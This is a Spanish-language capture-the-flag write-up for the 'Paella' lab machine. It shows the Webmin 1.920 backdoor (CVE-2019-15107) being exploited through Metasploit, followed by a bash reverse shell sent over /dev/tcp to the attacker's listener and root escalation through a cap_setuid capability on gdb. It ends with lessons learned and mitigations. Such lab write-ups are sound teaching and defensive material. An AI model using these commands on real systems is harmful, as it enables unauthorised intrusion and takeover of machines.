### Información General

|Campo|Detalle|
|---|---|
|**Nombre**|Paella|
|**Plataforma**|TheHackersLabs|
|**Dificultad**|Fácil|
|**OS**|Linux (Debian 10)|
|**IP objetivo**|192.168.241.190|
|**Fecha**|19/09/2026|
|**Autor del writeup**|elc0ket|

---

### Resumen del Ataque

Máquina Linux con únicamente SSH y un panel Webmin 1.920 expuesto en el puerto 10000. Esa versión de Webmin contiene una backdoor documentada (CVE-2019-15107) explotable sin autenticación, que en esta máquina otorga acceso como el usuario `paella` en lugar de root. Esto fuerza una segunda fase de escalada de privilegios que se resuelve con una capability `cap_setuid` asignada al binario `gdb`, permitiendo establecer el UID a 0 desde su interprete Python embebido y obteniendo una shell root.

---

### Técnicas Usadas

- Escaneo de puertos y fingerprinting con Nmap
- Identificación de versión con `whatweb`
- Búsqueda de exploits con `searchsploit`
- Explotación de backdoor Webmin 1.920 (CVE-2019-15107) con Metasploit
- Upgrade de shell Metasploit a TTY interactiva
- Enumeración SUID y Linux Capabilities (`getcap`)
- Escalada de privilegios vía `cap_setuid` en GDB (Python integrado)

---

### Desarrollo

#### 1. Reconocimiento — Escaneo de puertos

```
sudo nmap -p- -sS --min-rate 5000 -n -vvv -Pn -oN ports 192.168.241.190
```

![](images/IMG-20260919191525269.png)

Solo dos puertos. El 10000 con el nombre genérico `snet-sensor-mgmt` es sospechoso. Se lanza detección de versiones:

```
nmap -p 22,10000 -sC -sV -oN allport 192.168.241.190
```

![](images/IMG-20260919191525407.png)

```
http://192.168.241.190:10000/
```

![](images/IMG-20260919191525514.png)

**Webmin 1.920**. Se confirma con `whatweb`:

```
whatweb 192.168.241.190:10000                         
```

![](images/IMG-20260919191525633.png)

**2. Búsqueda de exploit — Webmin 1.920**

```
searchsploit webmin 1.920
```

![](images/IMG-20260919191525730.png)

Devuelve resultados relacionados con un backdoor en `password_change.cgi`. Se busca en Metasploit:

```
msfconsole
```

```
msf > search webmin 1.920
```

![](images/IMG-20260919191525840.png)

CVE-2019-15107: backdoor introducida en versiones de Webmin entre 1.882 y 1.920 que permite ejecución remota de comandos sin autenticación a través del endpoint `/password_change.cgi`.

**3. Explotación — Backdoor Webmin (sin autenticación)**

```
msf > use 0
```

```
msf exploit(linux/http/webmin_backdoor) > set payload cmd/unix/reverse_bash
```

```
msf exploit(linux/http/webmin_backdoor) > set RHOSTS 192.168.241.190
```

```
msf exploit(linux/http/webmin_backdoor) > set LHOST 192.168.241.128
```

```
msf exploit(linux/http/webmin_backdoor) > exploit
```

![](images/IMG-20260919191525949.png)

La shell llega como `paella`, no como `root`. En escenarios reales Webmin suele correr como root, pero aquí el proceso fue lanzado bajo el usuario del sistema. Se mejora la shell enviando una segunda reverse bash a un listener dedicado para trabajar con TTY completa:

```
bash -c 'bash -i &>/dev/tcp/192.168.241.128/1234 <&1' 
```

```
nc -lvnp 1234
```

![](images/IMG-20260919191526046.png)

TTY estabilizada:

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

```
paella@TheHackersLabs-Paella:/usr/share/webmin$ cd /home
paella@TheHackersLabs-Paella:/home$ cd paella/
```

**4. User flag**

```
paella@TheHackersLabs-Paella:~$ cat user.txt 
```

![](images/IMG-20260919191526137.png)

```
paella@TheHackersLabs-Paella:~$ whoami
```

![](images/IMG-20260919191526244.png)

```
paella@TheHackersLabs-Paella:~$ grep bash /etc/passwd
````

![](images/IMG-20260919191526347.png)

**5. Escalada de privilegios — Enumeración**

Se comprueban los vectores habituales:

**sudo -l** requiere contraseña (no disponible):

```
paella@TheHackersLabs-Paella:~$ sudo -l
````

![](images/IMG-20260919191526442.png)

**Binarios SUID** solo los estándar del sistema, nada aprovechable:

```
paella@TheHackersLabs-Paella:~$ find / -perm -4000 -type f 2>/dev/null
```

![](images/IMG-20260919191526535.png)

**Linux Capabilities** aquí está el vector:

```
paella@TheHackersLabs-Paella:~$ getcap -r / 2>/dev/null
```

![](images/IMG-20260919191526646.png)

`/usr/bin/gdb` tiene `cap_setuid+ep`: puede cambiar el UID del proceso a 0 sin ser root. GDB incluye un intérprete Python embebido, lo que hace trivial la explotación.

Se intenta copiar el binario al directorio actual (paso descartado la capability sigue siendo efectiva en el binario original):

```
paella@TheHackersLabs-Paella:~$ cd /bin
paella@TheHackersLabs-Paella:~$ cp $(which gdb) .
```

Se usa directamente `/usr/bin/gdb`:

```
paella@TheHackersLabs-Paella:~$ /usr/bin/gdb -nx -ex 'python import os; os.setuid(0)' -ex '!/bin/bash' -ex quit
```

```
root@TheHackersLabs-Paella:/bin# whoami
```

![](images/IMG-20260919191526745.png)

**6. Root flag**

```
root@TheHackersLabs-Paella:/bin# cd /root
root@TheHackersLabs-Paella:/root# cat root.txt 
```

![](images/IMG-20260919191526837.png)

--
### Lecciones Aprendidas

1. **Webmin 1.920 backdoor (CVE-2019-15107) es unauthenticated RCE directa:** La vulnerabilidad no requiere credenciales. Cualquier instancia de Webmin entre 1.882 y 1.920 expuesta a red es comprometible de forma inmediata. El exploit lleva disponible desde 2019 y Metasploit lo tiene integrado con rango `excellent`.
2. **Webmin no siempre corre como root:** En esta máquina el proceso corría bajo el usuario `paella`. Es un recordatorio de que el servicio explotado no determina directamente el nivel de privilegio obtenido: hay que comprobar `id` tras el acceso y no asumir root.
3. **La shell de Metasploit no siempre es suficiente:** La shell `cmd/unix/reverse_bash` del módulo no permite TTY completa (sin job control, sin `Ctrl+C`, sin comandos interactivos). El patrón de mejora — nueva reverse bash a un listener limpio + `script` + `stty` — es un flujo estándar que conviene automatizar mentalmente.
4. **`getcap -r /` es obligatorio en el checklist de escalada:** Los SUID no encontraron nada útil, pero las capabilities sí. `cap_setuid` en GDB es un vector de escalada tan potente como un SUID root porque su intérprete Python integrado permite llamar a `os.setuid(0)` directamente.
5. **Copiar un binario con capability no transfiere la capability:** El intento de `cp $(which gdb) .` fue innecesario y no habría funcionado para clonar la capability a otra ubicación. Las capabilities están asociadas al fichero en disco mediante atributos extendidos (`xattr`); `cp` no los copia por defecto. El binario original es el que hay que usar.

---

### Medidas de Mitigación

1. **Webmin 1.920 con backdoor (CVE-2019-15107)**
   Actualizar a una versión posterior a 1.930. Aplicar parches de seguridad críticos de forma inmediata. Nunca exponer paneles de administración web a redes no confiables sin VPN o firewall.

2. **Panel Webmin accesible directamente en red local sin autenticación previa**
   Restringir el acceso al puerto 10000 mediante firewall (iptables/nftables) a IPs de administración específicas.

3. **Webmin corriendo con UID de usuario del sistema**
   Revisar la configuración del servicio. Si Webmin gestiona el sistema completo, evaluar si el demonio necesita privilegios elevados y aplicar el principio de mínimo privilegio.

4. **cap_setuid asignada a /usr/bin/gdb**
   Eliminar la capability: `setcap -r /usr/bin/gdb`. Auditar periódicamente todas las capabilities del sistema (`getcap -r / 2>/dev/null`). Las capabilities son vectores de escalada silenciosos que no aparecen en búsquedas de SUID.





